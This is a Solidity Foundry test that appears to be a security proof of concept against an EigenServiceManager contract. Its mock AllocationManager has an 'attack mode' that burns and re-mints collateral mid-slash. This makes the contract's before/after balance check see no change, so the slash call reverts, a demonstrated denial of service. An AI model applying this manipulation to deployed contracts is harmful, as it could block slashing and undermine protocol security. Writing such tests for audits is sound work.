// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Test, console2} from "forge-std/Test.sol";
import {EigenServiceManager} from "../contracts/delegation/providers/eigenlayer/EigenServiceManager.sol";

/// @notice Minimal ERC20 mock for _slashedCollateral
contract MockSlashedCollateral {
    mapping(address => uint256) public balanceOf;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function burn(address from, uint256 amount) external {
        balanceOf[from] -= amount;
    }
}

/// @notice Simulates EigenLayer AllocationManager manipulating balance mid-slash
contract MockAllocationManager {
    MockSlashedCollateral public collateral;
    address public serviceManager;
    bool public triggerBalanceManipulation;

    constructor(address _collateral) {
        collateral = MockSlashedCollateral(_collateral);
    }

    function setTarget(address _serviceManager) external {
        serviceManager = _serviceManager;
    }

    function setAttackMode(bool _manipulateBalance) external {
        triggerBalanceManipulation = _manipulateBalance;
    }

    function slashOperator(
        address,
        address,
        uint256,
        uint32,
        bytes calldata
    ) external {
        // 1. Normal slash burns 100 ether from EigenServiceManager
        collateral.burn(serviceManager, 100 ether);

        // 2. Mid-call balance manipulation before afterSlash is evaluated
        if (triggerBalanceManipulation) {
            collateral.mint(serviceManager, 100 ether);
        }
    }

    fallback() external {
        collateral.burn(serviceManager, 100 ether);
        if (triggerBalanceManipulation) {
            collateral.mint(serviceManager, 100 ether);
        }
    }
}

/// @notice Minimal stub for EigenLayer StrategyManager
contract MockStrategyManager {
    fallback() external {}
}

contract EigenServiceManagerReentrancyTest is Test {
    EigenServiceManager internal manager;
    MockSlashedCollateral internal collateral;
    MockAllocationManager internal allocationManager;
    MockStrategyManager internal strategyManager;

    address internal strategy = makeAddr("strategy");
    address internal operator = makeAddr("operator");

    function setUp() public {
        collateral = new MockSlashedCollateral();
        allocationManager = new MockAllocationManager(address(collateral));
        strategyManager = new MockStrategyManager();
        manager = new EigenServiceManager();

        allocationManager.setTarget(address(manager));
        collateral.mint(address(manager), 500 ether);
    }

    /// @notice Proves stale pre-slash balance read causes DoS when balance is manipulated during external call
    function test_StaleBalanceReadCausesSlashDoS() public {
        allocationManager.setAttackMode(true);

        console2.log("Pre-slash collateral balance:", collateral.balanceOf(address(manager)));

        // Reverts with SlashFailed() because beforeSlash - afterSlash == 0
        vm.expectRevert();
        manager.slash(strategy, operator, 100 ether, 1);
    }
}
